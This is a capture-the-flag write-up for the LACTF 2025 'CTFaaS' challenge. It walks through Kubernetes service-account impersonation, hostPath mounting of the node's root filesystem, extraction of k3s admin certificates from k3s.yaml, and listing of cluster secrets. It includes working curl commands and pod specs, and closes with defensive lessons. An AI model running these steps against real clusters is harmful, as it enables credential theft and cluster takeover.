# CTFaaS Writeup - LACTF 2025

**Category:** Misc
**Flag:** `lactf{0h_n0_y0u_h4ck3d_my_p34f3c7ly_s3cur3_c7us73r}`

## TL;DR

Upload a malicious container that exploits Kubernetes service account impersonation, mounts the host filesystem, steals admin credentials, and reads the secret containing the flag.

---

## The Challenge

We're given a web app called "CTFaaS" (CTF as a Service) that lets you upload Docker containers and run them on a Kubernetes cluster. The goal? Find and read a secret hidden somewhere in the cluster.

When you visit the dashboard, you get a simple interface:
- Upload a `.tar` file (your Docker image)
- Specify a port
- Get logs back from your running container

Sounds innocent enough, right? But here's the thing - when your container runs in Kubernetes, it gets a "service account" which is basically an identity with certain permissions. The question is: what can we do with those permissions?

---

## Step 1: Recon - What Can We Actually Do?

First, I uploaded a basic container that just pokes around and checks what permissions we have. Every pod in Kubernetes gets a token mounted at `/var/run/secrets/kubernetes.io/serviceaccount/token` that it can use to talk to the Kubernetes API.

Using that token, I queried the API to see what our service account (`ctf-app`) is allowed to do:

```bash
# Check our permissions
curl -s --cacert $CA_CERT \
  -H "Authorization: Bearer $TOKEN" \
  "$API_SERVER/apis/authorization.k8s.io/v1/selfsubjectrulesreviews" \
  -X POST -H "Content-Type: application/json" \
  -d '{"apiVersion":"authorization.k8s.io/v1","kind":"SelfSubjectRulesReview","spec":{"namespace":"default"}}'
```

The interesting finding? We can **impersonate** another service account called `ctf-deployer-sa`. This is huge!

---

## Step 2: Impersonation - Becoming Someone Else

Kubernetes has this feature where one identity can pretend to be another (if allowed). Our `ctf-app` account can impersonate `ctf-deployer-sa` by adding a special header to API requests:

```bash
IMPERSONATE="Impersonate-User: system:serviceaccount:default:ctf-deployer-sa"

curl -s --cacert $CA_CERT \
  -H "Authorization: Bearer $TOKEN" \
  -H "$IMPERSONATE" \
  "$API_SERVER/api/v1/namespaces/hidden-vault/pods"
```

Now we're acting as `ctf-deployer-sa`. What can THIS account do? Turns out it can:
- Create pods in the `hidden-vault` namespace
- List and delete pods
- Read pod logs

But it still **cannot** read secrets directly. So we need another trick.

---

## Step 3: The Dead Ends

I tried a bunch of things that didn't work:

### Mounting Secrets Directly
Tried creating pods that mount secrets by name:
```json
"volumes": [{
  "name": "flag",
  "secret": {
    "secretName": "flag",
    "optional": true
  }
}]
```

I must have tried like 100 different secret names (flag, real-flag, ctf-flag, super-secret-flag, you name it). Either the secrets didn't exist or we didn't have permission to mount them.

### Using Different Service Accounts
Tried creating pods with various service account names (vault-reader, admin, flag-reader, etc.) hoping one would have secret access. Nope - those service accounts didn't exist.

---

## Step 4: The Breakthrough - HostPath Volumes

Then I tried something spicy - mounting the **host filesystem** into my container:

```json
{
  "volumes": [{
    "name": "hostfs",
    "hostPath": {
      "path": "/",
      "type": "Directory"
    }
  }],
  "volumeMounts": [{
    "name": "hostfs",
    "mountPath": "/host",
    "readOnly": true
  }]
}
```

And it worked! No PodSecurityPolicy or Pod Security Admission blocking us. Now my container can read the entire node's filesystem.

---

## Step 5: Stealing Admin Credentials

The cluster is running k3s (a lightweight Kubernetes distribution). k3s stores its admin kubeconfig at a well-known location: `/etc/rancher/k3s/k3s.yaml`

This file contains:
- `client-certificate-data`: An admin certificate (base64 encoded)
- `client-key-data`: The private key for that certificate (base64 encoded)

These are the keys to the kingdom - they authenticate as `system:admin` which can do literally anything in the cluster.

```bash
# Extract the certs from k3s.yaml
grep 'client-certificate-data:' /host/etc/rancher/k3s/k3s.yaml | awk '{print $2}' | base64 -d > /tmp/client.crt
grep 'client-key-data:' /host/etc/rancher/k3s/k3s.yaml | awk '{print $2}' | base64 -d > /tmp/client.key
```

---

## Step 6: Reading ALL the Secrets

Now with admin certs in hand, we can authenticate to the Kubernetes API using mutual TLS instead of a bearer token:

```bash
curl -sk --cert /tmp/client.crt --key /tmp/client.key \
  "https://kubernetes.default.svc/api/v1/namespaces/hidden-vault/secrets"
```

And boom - we get the full list of secrets in the `hidden-vault` namespace:

```
Secret: real-flag
  flag: lactf{0h_n0_y0u_h4ck3d_my_p34f3c7ly_s3cur3_c7us73r}
```

---

## The Final Exploit

Here's the condensed version of what the winning exploit does:

1. **Get a valid image name** - Query the API to find what Docker image our pod is using (needed to create new pods)

2. **Create a privileged pod** - Use impersonation to create a pod in `hidden-vault` namespace with:
   - hostPath volume mounting `/` to `/host`
   - A script that extracts admin creds and queries secrets

3. **Profit** - Read the logs to get the flag

```bash
#!/bin/bash
# Simplified exploit flow

TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
IMPERSONATE="Impersonate-User: system:serviceaccount:default:ctf-deployer-sa"

# Create pod with hostPath mount that:
# 1. Reads /host/etc/rancher/k3s/k3s.yaml
# 2. Extracts client cert and key
# 3. Uses them to list secrets in hidden-vault
# 4. Prints the flag
```

---

## The Vulnerability Chain

1. **Overly permissive impersonation** - `ctf-app` shouldn't be able to impersonate `ctf-deployer-sa`

2. **No Pod Security enforcement** - hostPath volumes should be blocked in a multi-tenant cluster

3. **Predictable credential location** - k3s stores admin creds in a known path on every node

4. **Admin creds on worker nodes** - In a properly secured cluster, worker nodes shouldn't have access to cluster admin credentials

---

## Lessons Learned

- Always check what you can impersonate - it's an often-overlooked privilege escalation path
- Pod Security Admission (or the old PodSecurityPolicy) is crucial - always restrict hostPath mounts
- k3s is great for development but needs hardening for production
- Defense in depth matters - any one of these fixes would have prevented the attack

---

## Files

The exploit container is just an Alpine image with curl, bash, and python3:

```dockerfile
FROM alpine:latest
RUN apk add --no-cache curl bash python3
COPY exploit.sh /exploit.sh
RUN chmod +x /exploit.sh
CMD ["/exploit.sh"]
```

Build it, tar it up, upload it, and grab your flag!

```bash
docker build -t exploit .
docker save exploit -o exploit.tar
curl -X POST -F "file=@exploit.tar" -F "port=8000" http://<server>:30000/deploy
# Wait a bit, then check logs
curl http://<server>:30000/logs/<challenge-id>
```

GG!
